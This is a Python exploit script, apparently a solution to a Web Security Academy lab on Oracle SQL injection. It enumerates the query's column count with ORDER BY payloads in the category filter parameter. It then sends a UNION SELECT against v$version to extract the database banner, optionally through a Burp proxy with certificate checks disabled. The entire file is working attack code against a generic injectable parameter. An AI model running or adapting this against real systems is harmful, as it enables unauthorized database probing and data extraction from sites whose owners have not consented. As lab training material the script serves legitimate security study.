# python sql_injection_solution_3.py -t https://0a92008c04af51a6800e0812004100da.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def find_column(self):
        i = 1
        while True:
            sqli_payload = f"Clothing, shoes and accessories' ORDER BY {i} --"
            url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            res = self.session.get(url)
            if res.status_code == 500:
                num_column = i - 1
                return num_column
            i += 1

    def exploit(self):
        num_column = self.find_column()
        print(f"[*] Found {num_column} in query")

        sqli_payload = f"Clothing, shoes and accessories' UNION SELECT NULL, 'Results: ' || banner FROM v$version --"
        url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        res = self.session.get(url)

        match = re.findall(r"(?<=Results:\s).*?(?=</td>)", res.text)

        return match

def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection attack, querying the database type and version on Oracle")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)

    banners = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    for result in banners:
        print(result)

if __name__ == "__main__":
    main()
